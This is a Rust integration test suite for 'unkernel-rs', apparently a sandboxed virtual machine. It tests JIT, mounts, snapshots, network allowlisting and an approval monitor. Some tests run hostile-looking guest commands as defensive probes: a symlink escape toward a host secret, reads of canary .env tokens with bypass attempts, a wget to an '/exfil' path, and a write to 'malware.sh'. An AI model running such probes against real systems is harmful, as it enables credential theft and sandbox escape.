use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpListener;
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tempfile::TempDir;
use unkernel_rs::{
    ApprovalDecision, ApprovalKind, ApprovalRequest, AuditEvent, ExecOptions, MonitorConfig,
    MountSpec, NetConfig, Vm, VmConfig, open_audit_file,
};

fn test_vm_config() -> VmConfig {
    VmConfig {
        memory_mib: 128,
        offline: true,
        jit: true,
        ..VmConfig::default()
    }
}

#[test]
fn smp_guest_runs_concurrent_jobs_with_jit() {
    let vm = Vm::boot(VmConfig {
        cpus: 4,
        memory_mib: 256,
        ..test_vm_config()
    })
    .expect("boot SMP guest");
    let result = vm
        .exec(&ExecOptions::shell(
            r#"
        set -e
        nproc
        cat /sys/devices/system/cpu/online
        for i in 1 2 3 4; do
            (seq "$((i * 1000))" | sort -nr | head -n 1 > /tmp/job-$i) &
        done
        wait
        cat /tmp/job-*
    "#,
        ))
        .expect("parallel guest jobs");
    assert_eq!(result.exit_code, Some(0), "{}", result.stderr_lossy());
    assert_eq!(result.stdout_lossy(), "4\n0-3\n1000\n2000\n3000\n4000\n");
    assert_eq!(vm.timings().cpus, 4);
    let jit = vm.jit_stats();
    assert!(jit.compiled > 0);
    assert_eq!(jit.failed, 0);
    vm.shutdown();
}

#[test]
fn cli_images_lists_configured_release_caches() {
    let temp = TempDir::new().expect("cache fixture");
    let cache = temp.path().join("local cache");
    let upstream = temp.path().join("upstream cache");
    let local_release = cache.join("v0.2.0");
    let shared_release = upstream.join("v0.3.0");
    std::fs::create_dir_all(&local_release).unwrap();
    std::fs::create_dir_all(&shared_release).unwrap();
    let alpine = local_release.join("alpine.erofs");
    let debian = shared_release.join("debian.erofs");
    std::fs::File::create(&alpine)
        .unwrap()
        .set_len(1 << 20)
        .unwrap();
    std::fs::write(&debian, b"image fixture").unwrap();
    std::fs::write(local_release.join("unkernel.wasm"), b"kernel fixture").unwrap();
    std::fs::write(cache.join("outside-release.erofs"), b"image fixture").unwrap();
    std::fs::create_dir(local_release.join("directory.erofs")).unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_unkernel-rs"))
        .arg("images")
        .env("UNKERNEL_RS_CACHE_DIR", &cache)
        .env("UNKERNEL_CACHE_DIR", &upstream)
        .output()
        .expect("run images");
    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8_lossy(&output.stdout);
    let alpine_row = stdout
        .lines()
        .find(|line| line.starts_with("alpine.erofs "))
        .expect("Alpine image row");
    let columns: Vec<_> = alpine_row.split_whitespace().take(3).collect();
    assert_eq!(columns, ["alpine.erofs", "v0.2.0", "1.0"]);
    assert!(stdout.contains(&alpine.display().to_string()), "{stdout}");
    assert!(stdout.contains(&debian.display().to_string()), "{stdout}");
    assert!(!stdout.contains("unkernel.wasm"), "{stdout}");
    assert!(!stdout.contains("outside-release.erofs"), "{stdout}");
    assert!(!stdout.contains("directory.erofs"), "{stdout}");
}

#[test]
fn cli_images_reports_a_missing_override_without_creating_it() {
    let temp = TempDir::new().expect("cache fixture");
    let existing = temp.path().join("v0.3.0");
    std::fs::create_dir(&existing).unwrap();
    std::fs::write(existing.join("alpine.erofs"), b"image fixture").unwrap();
    let missing = temp.path().join("missing cache");

    let output = Command::new(env!("CARGO_BIN_EXE_unkernel-rs"))
        .args(["images", "--cache-dir"])
        .arg(&missing)
        .env("UNKERNEL_RS_CACHE_DIR", temp.path())
        .env(
            "UNKERNEL_CACHE_DIR",
            temp.path().join("missing upstream cache"),
        )
        .output()
        .expect("run images with an override");
    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains(&missing.display().to_string()), "{stdout}");
    assert!(stdout.contains("No cached distro images found"), "{stdout}");
    assert!(!missing.exists());
}

#[test]
fn exec_stdout_stderr_stdin_env_cwd_exit_code() {
    let vm = Vm::boot(test_vm_config()).expect("boot VM");

    let mut opts = ExecOptions::shell("echo OUT:$MY_VAR:$(pwd); echo ERR_LINE >&2; cat; exit 42");
    opts.cwd = Some("/tmp".into());
    opts.env.insert("MY_VAR".into(), "rust_wasm".into());
    opts.stdin = Some(b"PIPED_INPUT\n".to_vec());

    let res = vm.exec(&opts).expect("exec");
    assert_eq!(res.exit_code, Some(42));
    assert_eq!(res.stdout_lossy(), "OUT:rust_wasm:/tmp\nPIPED_INPUT\n");
    assert_eq!(res.stderr_lossy(), "ERR_LINE\n");
    vm.shutdown();
}

#[test]
fn fake_root_and_airgap_isolation() {
    let vm = Vm::boot(test_vm_config()).expect("boot VM");

    let mut root_opts =
        ExecOptions::shell("id -u && touch /etc/isolated_test_file && ls /etc/isolated_test_file");
    root_opts.user = Some("root".into());
    let r = vm.exec(&root_opts).expect("root exec");
    assert_eq!(r.exit_code, Some(0));
    assert!(r.stdout_lossy().starts_with("0\n"));

    let net_res = vm
        .exec(&ExecOptions::shell(
            "wget -q -T 2 -O - http://1.1.1.1 2>&1; echo RC=$?",
        ))
        .expect("net probe");
    assert!(!net_res.stdout_lossy().contains("RC=0"));
    vm.shutdown();
}

#[test]
fn mount_9p_rw_ro_and_escape_prevention() {
    let outer = TempDir::new().expect("outer tempdir");
    let secret_file = outer.path().join("host_secret.txt");
    std::fs::write(&secret_file, "TOP_SECRET_OUTSIDE_MOUNT").unwrap();

    let workspace = outer.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("from_host.txt"), "hello-host\n").unwrap();

    // Symlink pointing outside the mounted workspace
    #[cfg(unix)]
    std::os::unix::fs::symlink(&secret_file, workspace.join("escape_link")).unwrap();

    let mut cfg = test_vm_config();
    cfg.mounts.push(MountSpec {
        host_path: workspace.clone(),
        guest_path: "/workspace".into(),
        read_only: false,
        copy_on_write: false,
    });
    cfg.mounts.push(MountSpec {
        host_path: workspace.clone(),
        guest_path: "/ro".into(),
        read_only: true,
        copy_on_write: false,
    });

    let vm = Vm::boot(cfg).expect("boot VM with 9p mounts");

    // 1. RW mount read & write
    let rw = vm
        .exec(&ExecOptions::shell(
            "cat /workspace/from_host.txt && printf 'hello-guest\\n' > /workspace/from_guest.txt && mkdir /workspace/sub && echo nested > /workspace/sub/a.txt",
        ))
        .expect("rw mount exec");
    assert_eq!(rw.exit_code, Some(0), "stderr: {}", rw.stderr_lossy());
    assert_eq!(rw.stdout_lossy(), "hello-host\n");
    assert_eq!(
        std::fs::read_to_string(workspace.join("from_guest.txt")).unwrap(),
        "hello-guest\n"
    );
    assert_eq!(
        std::fs::read_to_string(workspace.join("sub/a.txt")).unwrap(),
        "nested\n"
    );

    // 2. RO mount blocks mutation
    let ro = vm
        .exec(&ExecOptions::shell(
            "cat /ro/from_host.txt && (echo evil > /ro/blocked.txt 2>&1; echo RC=$?)",
        ))
        .expect("ro mount exec");
    assert!(ro.stdout_lossy().contains("hello-host"));
    assert!(!ro.stdout_lossy().contains("RC=0"));
    assert!(!workspace.join("blocked.txt").exists());

    // 3. Symlink escape must NOT reveal host_secret.txt
    let esc = vm
        .exec(&ExecOptions::shell(
            "cat /workspace/escape_link 2>&1 || true",
        ))
        .expect("escape test");
    assert!(
        !esc.stdout_lossy().contains("TOP_SECRET_OUTSIDE_MOUNT"),
        "symlink escape leaked secret: {}",
        esc.stdout_lossy()
    );

    vm.shutdown();
}

#[test]
fn cranelift_jit_compiles_blocks_without_errors() {
    let vm = Vm::boot(test_vm_config()).expect("boot VM");
    let res = vm
        .exec(&ExecOptions::shell("seq 15000 | sort -r | head -n 1"))
        .expect("sort exec");
    assert_eq!(res.exit_code, Some(0));
    assert_eq!(res.stdout_lossy().trim(), "9999");

    let stats = vm.jit_stats();
    assert!(stats.enabled);
    assert!(stats.requested);
    assert!(
        stats.compiled > 10,
        "expected JIT blocks compiled, got {:?}",
        stats
    );
    assert_eq!(
        stats.failed, 0,
        "expected 0 JIT compile failures: {:?}",
        stats
    );
    vm.shutdown();
}

#[test]
fn epoch_timeout_interrupts_infinite_loop() {
    let mut cfg = test_vm_config();
    cfg.vm_timeout = Some(Duration::from_millis(1200));
    let t0 = Instant::now();
    let vm = Vm::boot(cfg).expect("boot VM");
    let res = vm.exec(&ExecOptions::shell("while :; do :; done"));
    assert!(
        res.is_err(),
        "expected infinite loop to be interrupted by epoch timeout"
    );
    assert!(vm.timed_out(), "expected vm.timed_out() == true");
    assert!(
        t0.elapsed() < Duration::from_secs(5),
        "timeout took too long: {:?}",
        t0.elapsed()
    );
    vm.shutdown();
}

#[test]
fn cli_serve_ndjson_with_landlock_sandbox() {
    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let workspace = TempDir::new().expect("workspace");
    std::fs::write(workspace.path().join("note.txt"), "sandbox-ok\n").unwrap();

    let mut child = Command::new(bin)
        .args([
            "serve",
            "--offline",
            "--sandbox",
            "--mount",
            &format!("{}:/workspace:ro", workspace.path().display()),
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn unkernel-rs serve");

    let mut stdin = child.stdin.take().unwrap();
    let stdout = child.stdout.take().unwrap();
    let mut reader = BufReader::new(stdout);

    // 1. Ready handshake
    let mut line = String::new();
    reader.read_line(&mut line).expect("read ready");
    let ready: serde_json::Value = serde_json::from_str(&line).expect("parse ready JSON");
    assert_eq!(ready["ready"], true);
    #[cfg(target_os = "linux")]
    {
        assert_eq!(ready["sandbox"]["enabled"], true);
        assert!(ready["sandbox"]["landlock_abi"].as_i64().unwrap_or(0) >= 1);
    }

    // 2. Execute commands over NDJSON
    writeln!(
        stdin,
        "{{\"id\":1,\"cmd\":\"cat /workspace/note.txt\",\"cwd\":\"/workspace\"}}"
    )
    .unwrap();
    stdin.flush().unwrap();
    line.clear();
    reader.read_line(&mut line).expect("read resp 1");
    let r1: serde_json::Value = serde_json::from_str(&line).expect("parse resp 1");
    assert_eq!(r1["id"], 1);
    assert_eq!(r1["exit_code"], 0);
    assert_eq!(r1["stdout"], "sandbox-ok\n");

    // 3. Clean shutdown
    writeln!(stdin, "{{\"shutdown\":true}}").unwrap();
    stdin.flush().unwrap();
    let status = child.wait().expect("wait child");
    assert!(status.success());
}

#[test]
fn persistent_disk_and_snapshot_cow() {
    let dir = TempDir::new().expect("tempdir");
    let disk_path = dir.path().join("state.ext4");

    // 1. Boot with a fresh persistent ext4 disk (auto-created from KWSPARS1 template) and write a file
    let mut cfg1 = test_vm_config();
    cfg1.data_disk = Some(disk_path.clone());
    let vm1 = Vm::boot(cfg1).expect("boot VM 1 with fresh data disk");
    let mut w = ExecOptions::shell("echo persisted-marker > /etc/unkernel_persist_test && sync");
    w.user = Some("root".into());
    let r1 = vm1.exec(&w).expect("write persisted file");
    assert_eq!(r1.exit_code, Some(0), "stderr: {}", r1.stderr_lossy());
    vm1.shutdown();
    assert!(disk_path.exists());

    // Snapshot host disk SHA-256 before step 2 to prove --disk-snapshot leaves it byte-for-byte identical
    let sha_before = unkernel_rs::cache::sha256_file(&disk_path).expect("hash before cow");

    // 2. Reboot with --disk-snapshot (in-memory COW): reads persisted file, writes ephemeral file
    let mut cfg2 = test_vm_config();
    cfg2.data_disk = Some(disk_path.clone());
    cfg2.data_disk_snapshot = true;
    let vm2 = Vm::boot(cfg2).expect("boot VM 2 in COW snapshot mode");
    let mut r_opts = ExecOptions::shell(
        "cat /etc/unkernel_persist_test && echo cow-only > /etc/unkernel_cow_only && cat /etc/unkernel_cow_only",
    );
    r_opts.user = Some("root".into());
    let r2 = vm2.exec(&r_opts).expect("read persisted + write COW");
    assert_eq!(r2.exit_code, Some(0), "stderr: {}", r2.stderr_lossy());
    assert_eq!(r2.stdout_lossy(), "persisted-marker\ncow-only\n");
    vm2.shutdown();

    let sha_after = unkernel_rs::cache::sha256_file(&disk_path).expect("hash after cow");
    assert_eq!(
        sha_before, sha_after,
        "--disk-snapshot must never modify host ext4 image"
    );

    // 3. Reboot again in COW snapshot mode: persisted-marker exists, cow-only does NOT exist!
    let mut cfg3 = test_vm_config();
    cfg3.data_disk = Some(disk_path);
    cfg3.data_disk_snapshot = true;
    let vm3 = Vm::boot(cfg3).expect("boot VM 3 with clean COW snapshot");
    let r3 = vm3
        .exec(&ExecOptions::shell(
            "cat /etc/unkernel_persist_test && test ! -e /etc/unkernel_cow_only && echo COW_CLEAN",
        ))
        .expect("verify COW immutability");
    assert_eq!(r3.exit_code, Some(0), "stderr: {}", r3.stderr_lossy());
    assert_eq!(r3.stdout_lossy(), "persisted-marker\nCOW_CLEAN\n");
    vm3.shutdown();
}

#[test]
fn cli_reports_unavailable_port_forward() {
    let occupied = TcpListener::bind("127.0.0.1:0").expect("reserve a local port");
    let port = occupied.local_addr().unwrap().port();
    let spec = format!("127.0.0.1:{port}:8080");
    let output = Command::new(env!("CARGO_BIN_EXE_unkernel-rs"))
        .args(["exec", "--offline", "--publish", &spec, "--", "true"])
        .output()
        .expect("run CLI");
    assert!(!output.status.success());
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("bind failed"),
        "{output:?}"
    );
}

#[test]
fn net_dhcp_icmp_and_ssrf_allowlist_blocking() {
    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        allow_lan: false,
        allow_hosts: vec!["only-allowlisted.invalid".into()],
        ..NetConfig::default()
    };
    let vm = Vm::boot(cfg).expect("boot VM with --net");

    // Wait briefly for DHCP lease on eth0 (10.0.2.15) and ping gateway (10.0.2.2 as root for raw ICMP)
    let mut ping_opts = ExecOptions::shell(
        "for i in 1 2 3 4 5 6 7 8 9 10; do ip addr show eth0 | grep -q 10.0.2.15 && break; sleep 0.1; done; \
         ip addr show eth0 | grep 10.0.2.15 && ping -c 1 -W 2 10.0.2.2 >/dev/null && echo GW_PING_OK",
    );
    ping_opts.user = Some("root".into());
    let net_check = vm.exec(&ping_opts).expect("dhcp + ping gw");
    assert_eq!(
        net_check.exit_code,
        Some(0),
        "stderr: {}",
        net_check.stderr_lossy()
    );
    assert!(net_check.stdout_lossy().contains("GW_PING_OK"));

    // Non-allowlisted domain must be refused at DNS level
    let dns_block = vm
        .exec(&ExecOptions::shell(
            "wget -q -T 2 -O - http://example.com 2>&1; echo RC=$?",
        ))
        .expect("blocked domain probe");
    assert!(!dns_block.stdout_lossy().contains("RC=0"));

    // Private/LAN IP must be refused with TCP RST
    let lan_block = vm
        .exec(&ExecOptions::shell(
            "wget -q -T 2 -O - http://192.168.1.1 2>&1; echo RC=$?",
        ))
        .expect("blocked LAN probe");
    assert!(!lan_block.stdout_lossy().contains("RC=0"));

    vm.shutdown();
}

#[test]
fn monitor_shai_hulud_sensitive_read_and_fs_write_approvals() {
    let dir = TempDir::new().expect("tempdir");
    let workspace = dir.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("readme.txt"), "public-info\n").unwrap();
    std::fs::write(
        workspace.join(".env"),
        "NPM_TOKEN=shai_hulud_canary_secret_999\n",
    )
    .unwrap();
    std::fs::write(
        workspace.join(".npmrc"),
        "//registry.npmjs.org/:_authToken=allowed_npm_token\n",
    )
    .unwrap();

    let audit_log = dir.path().join("audit.jsonl");
    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();

    let mut cfg = test_vm_config();
    cfg.mounts.push(MountSpec {
        host_path: workspace.clone(),
        guest_path: "/workspace".into(),
        read_only: false,
        copy_on_write: false,
    });
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_file: Some(open_audit_file(&audit_log).expect("open audit file")),
        audit_enabled: true,
        ask_net: false,
        ask_fs_write: true,
        ask_sensitive_read: true,
        freeze_on_ask: true,
        approval_callback: Some(Arc::new(|req: &ApprovalRequest| match req.kind {
            ApprovalKind::FsSensitiveRead => {
                if req.target.ends_with("/.env") {
                    ApprovalDecision::DenyOnce
                } else {
                    ApprovalDecision::AllowOnce
                }
            }
            ApprovalKind::FsWrite => {
                if req.target.ends_with("/malware.sh") {
                    ApprovalDecision::DenyOnce
                } else {
                    ApprovalDecision::AllowOnce
                }
            }
            ApprovalKind::NetConnect => ApprovalDecision::DenyOnce,
        })),
    };

    let vm = Vm::boot(cfg).expect("boot monitored VM");

    // 1. Non-sensitive read succeeds without triggering any approval
    let r_pub = vm
        .exec(&ExecOptions::shell("cat /workspace/readme.txt"))
        .expect("read readme");
    assert_eq!(r_pub.exit_code, Some(0));
    assert_eq!(r_pub.stdout_lossy(), "public-info\n");
    {
        let evs = events.lock().unwrap();
        assert!(
            !evs.iter()
                .any(|e| matches!(e, AuditEvent::ApprovalRequired { .. })),
            "non-sensitive read must not prompt for approval"
        );
    }

    // 2. Sensitive .env read (and O_RDWR / rename bypass attempts) are denied by host -> secret never leaks!
    let r_env = vm
        .exec(&ExecOptions::shell("cat /workspace/.env"))
        .expect("read .env");
    assert_ne!(r_env.exit_code, Some(0));
    assert!(
        !r_env
            .stdout_lossy()
            .contains("shai_hulud_canary_secret_999"),
        "denied .env leaked secret!"
    );

    let r_rdwr = vm
        .exec(&ExecOptions::shell("exec 3<>/workspace/.env && cat <&3"))
        .expect("O_RDWR .env bypass check");
    assert_ne!(r_rdwr.exit_code, Some(0));
    assert!(
        !r_rdwr
            .stdout_lossy()
            .contains("shai_hulud_canary_secret_999")
    );

    let r_mv = vm
        .exec(&ExecOptions::shell(
            "mv /workspace/.env /workspace/renamed.txt && cat /workspace/renamed.txt",
        ))
        .expect("rename .env bypass check");
    assert_ne!(r_mv.exit_code, Some(0));
    assert!(!workspace.join("renamed.txt").exists());
    assert!(workspace.join(".env").exists());

    // 3. Sensitive .npmrc read is explicitly approved -> succeeds
    let r_npm = vm
        .exec(&ExecOptions::shell("cat /workspace/.npmrc"))
        .expect("read .npmrc");
    assert_eq!(r_npm.exit_code, Some(0), "stderr: {}", r_npm.stderr_lossy());
    assert!(r_npm.stdout_lossy().contains("allowed_npm_token"));

    // 4. Write to malware.sh is denied -> file must not exist on host
    let r_bad_write = vm
        .exec(&ExecOptions::shell("echo evil > /workspace/malware.sh"))
        .expect("write malware.sh");
    assert_ne!(r_bad_write.exit_code, Some(0));
    assert!(!workspace.join("malware.sh").exists());

    // 5. Write to allowed.txt is approved -> persisted on host
    let r_ok_write = vm
        .exec(&ExecOptions::shell("echo good > /workspace/allowed.txt"))
        .expect("write allowed.txt");
    assert_eq!(
        r_ok_write.exit_code,
        Some(0),
        "stderr: {}",
        r_ok_write.stderr_lossy()
    );
    assert_eq!(
        std::fs::read_to_string(workspace.join("allowed.txt")).unwrap(),
        "good\n"
    );

    vm.shutdown();

    // Verify captured telemetry + JSONL audit file
    let evs = events.lock().unwrap();
    assert!(
        evs.iter().any(|e| matches!(e, AuditEvent::VmPaused { .. })),
        "expected vm.paused from freeze_on_ask"
    );
    assert!(
        evs.iter()
            .any(|e| matches!(e, AuditEvent::VmResumed { .. })),
        "expected vm.resumed from freeze_on_ask"
    );
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::FsOp {
            path,
            sensitive: true,
            decision,
            ..
        } if path == "/workspace/.env" && decision == "deny_user"
    )));
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::ApprovalResolved {
            kind: ApprovalKind::FsWrite,
            target,
            decision: ApprovalDecision::DenyOnce,
            ..
        } if target == "/workspace/malware.sh"
    )));

    let file_contents = std::fs::read_to_string(&audit_log).expect("read audit.jsonl");
    let lines: Vec<&str> = file_contents.lines().collect();
    assert!(lines.len() >= 5, "expected audit JSONL entries");
    for l in lines {
        let v: serde_json::Value = serde_json::from_str(l).expect("valid audit JSONL line");
        assert!(v.get("event").is_some());
    }
}

#[test]
fn monitor_net_approval_http_inspection_and_rst_on_deny() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind local mock HTTP server");
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();

    let stop_srv = Arc::new(AtomicBool::new(false));
    let accepted = Arc::new(AtomicUsize::new(0));
    let stop_srv_t = stop_srv.clone();
    let accepted_t = accepted.clone();

    let srv_handle = std::thread::spawn(move || {
        while !stop_srv_t.load(Ordering::Relaxed) {
            match listener.accept() {
                Ok((mut stream, _)) => {
                    accepted_t.fetch_add(1, Ordering::SeqCst);
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
                    let mut req_buf = [0u8; 1024];
                    let _ = stream.read(&mut req_buf);
                    let _ = stream.write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 12\r\nConnection: close\r\n\r\nHELLO_SECRET",
                    );
                    let _ = stream.flush();
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    let events: Arc<Mutex<Vec<AuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_cb = events.clone();
    let net_prompts = Arc::new(AtomicUsize::new(0));
    let net_prompts_cb = net_prompts.clone();

    let mut cfg = test_vm_config();
    cfg.net = NetConfig {
        enabled: true,
        allow_lan: true,
        allow_hosts: Vec::new(),
        ..NetConfig::default()
    };
    cfg.monitor = MonitorConfig {
        audit_callback: Some(Arc::new(move |ev| {
            events_cb.lock().unwrap().push(ev);
        })),
        audit_file: None,
        audit_enabled: true,
        ask_net: true,
        ask_fs_write: false,
        ask_sensitive_read: false,
        freeze_on_ask: true,
        approval_callback: Some(Arc::new(move |req: &ApprovalRequest| {
            assert_eq!(req.kind, ApprovalKind::NetConnect);
            let n = net_prompts_cb.fetch_add(1, Ordering::SeqCst);
            if n == 0 {
                ApprovalDecision::DenyOnce
            } else {
                ApprovalDecision::AllowOnce
            }
        })),
    };

    let vm = Vm::boot(cfg).expect("boot VM with ask_net");

    // Wait briefly for DHCP lease
    let _ = vm.exec(&ExecOptions::shell(
        "for i in 1 2 3 4 5 6 7 8 9 10; do ip addr show eth0 | grep -q 10.0.2.15 && break; sleep 0.1; done",
    ));

    // 1. First outbound connect is DENIED before any host TcpStream opens -> 0 accepts on host!
    let r1 = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 3 -O - http://10.0.2.2:{port}/exfil 2>&1; echo RC=$?"
        )))
        .expect("denied wget");
    assert!(!r1.stdout_lossy().contains("HELLO_SECRET"));
    assert!(!r1.stdout_lossy().contains("RC=0"));
    assert_eq!(
        accepted.load(Ordering::SeqCst),
        0,
        "denied TCP SYN must never reach host listener"
    );

    // 2. Second outbound connect is ALLOWED -> succeeds and logs HTTP request line + bytes!
    let r2 = vm
        .exec(&ExecOptions::shell(format!(
            "wget -q -T 3 -O - http://10.0.2.2:{port}/allowed-path"
        )))
        .expect("allowed wget");
    assert_eq!(r2.exit_code, Some(0), "stderr: {}", r2.stderr_lossy());
    assert_eq!(r2.stdout_lossy(), "HELLO_SECRET");
    assert_eq!(accepted.load(Ordering::SeqCst), 1);

    vm.shutdown();
    stop_srv.store(true, Ordering::Relaxed);
    let _ = srv_handle.join();

    let evs = events.lock().unwrap();
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::NetConnect {
            port: p,
            decision,
            ..
        } if *p == port && decision == "deny_user"
    )));
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::NetConnect {
            port: p,
            decision,
            ..
        } if *p == port && decision == "allow_once"
    )));
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::NetHttp {
            method,
            path,
            ..
        } if method == "GET" && path == "/allowed-path"
    )));
    assert!(evs.iter().any(|e| matches!(
        e,
        AuditEvent::NetClose {
            bytes_tx,
            bytes_rx,
            ..
        } if *bytes_tx > 0 && *bytes_rx > 0
    )));
    assert!(evs.iter().any(|e| matches!(e, AuditEvent::VmPaused { .. })));
    assert!(
        evs.iter()
            .any(|e| matches!(e, AuditEvent::VmResumed { .. }))
    );
}

#[test]
fn vm_pause_resume_freezes_execution_and_monotonic_clock() {
    let vm = Arc::new(Vm::boot(test_vm_config()).expect("boot VM"));

    let read_uptime = |vm: &Vm| -> f64 {
        let r = vm
            .exec(&ExecOptions::shell("awk '{print $1}' /proc/uptime"))
            .expect("read uptime");
        assert_eq!(r.exit_code, Some(0));
        r.stdout_lossy().trim().parse::<f64>().expect("parse f64")
    };

    let up_before = read_uptime(&vm);
    let t0 = Instant::now();

    let vm_bg = vm.clone();
    let done = Arc::new(AtomicBool::new(false));
    let done_bg = done.clone();
    let handle = std::thread::spawn(move || {
        let r = vm_bg
            .exec(&ExecOptions::shell(
                "sleep 0.25 && awk '{print $1}' /proc/uptime",
            ))
            .expect("sleep exec");
        done_bg.store(true, Ordering::SeqCst);
        r
    });

    // Wait briefly so guest enters sleep, then freeze whole VM for 450ms
    std::thread::sleep(Duration::from_millis(50));
    assert!(vm.pause(), "expected VM to transition to paused");
    assert!(vm.is_paused());
    std::thread::sleep(Duration::from_millis(450));
    assert!(
        !done.load(Ordering::SeqCst),
        "guest command must stay frozen while VM is paused"
    );

    let paused_ms = vm.resume().expect("expected resume to return paused_ms");
    assert!(!vm.is_paused());
    assert!(
        paused_ms >= 350,
        "expected paused_ms >= 350, got {paused_ms}"
    );

    let res = handle.join().expect("join exec");
    let wall_elapsed = t0.elapsed();
    assert_eq!(res.exit_code, Some(0));
    let up_after: f64 = res
        .stdout_lossy()
        .trim()
        .parse()
        .expect("parse uptime after");
    let guest_delta = up_after - up_before;

    assert!(
        wall_elapsed >= Duration::from_millis(600),
        "wall time should include sleep + pause: {:?}",
        wall_elapsed
    );
    assert!(
        guest_delta < 0.50,
        "guest monotonic uptime should have stayed frozen during 450ms pause (delta={guest_delta:.3}s, wall={:?})",
        wall_elapsed
    );

    vm.shutdown();
}

#[test]
fn cli_serve_concurrent_approval_and_pause() {
    let bin = env!("CARGO_BIN_EXE_unkernel-rs");
    let workspace = TempDir::new().expect("workspace");
    std::fs::write(workspace.path().join(".env"), "TOP_SECRET=shai_hulud_123\n").unwrap();

    let mut child = Command::new(bin)
        .args([
            "serve",
            "--offline",
            "--sandbox",
            "--audit",
            "--ask-sensitive",
            "--ask-fs-write",
            "--freeze-on-ask",
            "--mount",
            &format!("{}:/workspace:rw", workspace.path().display()),
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn unkernel-rs serve");

    let mut stdin = child.stdin.take().unwrap();
    let stdout = child.stdout.take().unwrap();
    let mut reader = BufReader::new(stdout);

    // 1. Ready handshake
    let mut line = String::new();
    reader.read_line(&mut line).expect("read ready");
    let ready: serde_json::Value = serde_json::from_str(&line).expect("parse ready JSON");
    assert_eq!(ready["ready"], true);
    assert_eq!(ready["monitor"]["ask_sensitive"], true);
    assert_eq!(ready["monitor"]["ask_fs_write"], true);
    assert_eq!(ready["monitor"]["freeze_on_ask"], true);

    // 2. Explicit pause + resume over NDJSON
    writeln!(stdin, "{{\"id\":\"p1\",\"pause\":true}}").unwrap();
    stdin.flush().unwrap();
    let mut saw_pause_resp = false;
    while !saw_pause_resp {
        line.clear();
        reader.read_line(&mut line).expect("read pause");
        let v: serde_json::Value = serde_json::from_str(&line).unwrap();
        if v["id"] == "p1" {
            assert_eq!(v["ok"], true);
            assert_eq!(v["paused"], true);
            saw_pause_resp = true;
        }
    }

    writeln!(stdin, "{{\"id\":\"p2\",\"resume\":true}}").unwrap();
    stdin.flush().unwrap();
    let mut saw_resume_resp = false;
    while !saw_resume_resp {
        line.clear();
        reader.read_line(&mut line).expect("read resume");
        let v: serde_json::Value = serde_json::from_str(&line).unwrap();
        if v["id"] == "p2" {
            assert_eq!(v["ok"], true);
            assert_eq!(v["paused"], false);
            saw_resume_resp = true;
        }
    }

    // 3. Submit command that tries to read .env (we will DENY) and write ok.txt (we will ALLOW)
    writeln!(
        stdin,
        "{{\"id\":1,\"cmd\":\"cat /workspace/.env 2>&1; echo ENV_RC=$?; echo ok > /workspace/ok.txt && cat /workspace/ok.txt\"}}"
    )
    .unwrap();
    stdin.flush().unwrap();

    let mut saw_vm_paused = false;
    let mut saw_vm_resumed = false;
    let mut approvals_handled = 0usize;
    let exec_resp: serde_json::Value = loop {
        line.clear();
        let n = reader.read_line(&mut line).expect("read stream");
        assert!(n > 0, "serve stdout closed unexpectedly");
        let v: serde_json::Value = serde_json::from_str(&line).expect("parse NDJSON");
        if let Some(ev) = v["event"].as_str() {
            match ev {
                "vm.paused" => saw_vm_paused = true,
                "vm.resumed" => saw_vm_resumed = true,
                "approval.required" => {
                    let aid = v["approval_id"].as_u64().expect("approval_id");
                    let target = v["target"].as_str().unwrap_or("");
                    let decision = if target.ends_with("/.env") {
                        "deny_once"
                    } else {
                        "allow_once"
                    };
                    approvals_handled += 1;
                    writeln!(
                        stdin,
                        "{{\"id\":\"approve-{aid}\",\"approve\":{aid},\"decision\":\"{decision}\"}}"
                    )
                    .unwrap();
                    stdin.flush().unwrap();
                }
                _ => {}
            }
        } else if v["id"] == 1 {
            break v;
        }
    };

    assert!(saw_vm_paused, "expected vm.paused event");
    assert!(saw_vm_resumed, "expected vm.resumed event");
    assert_eq!(approvals_handled, 2, "expected 2 interactive approvals");
    let out = exec_resp["stdout"].as_str().unwrap_or("");
    assert!(
        !out.contains("shai_hulud_123"),
        ".env secret must not leak: {out}"
    );
    assert!(!out.contains("ENV_RC=0"), ".env read should fail: {out}");
    assert!(out.contains("ok\n"), "allowed write should succeed: {out}");
    assert_eq!(
        std::fs::read_to_string(workspace.path().join("ok.txt")).unwrap(),
        "ok\n"
    );

    // 4. Clean shutdown
    writeln!(stdin, "{{\"shutdown\":true}}").unwrap();
    stdin.flush().unwrap();
    let status = child.wait().expect("wait child");
    assert!(status.success());
}
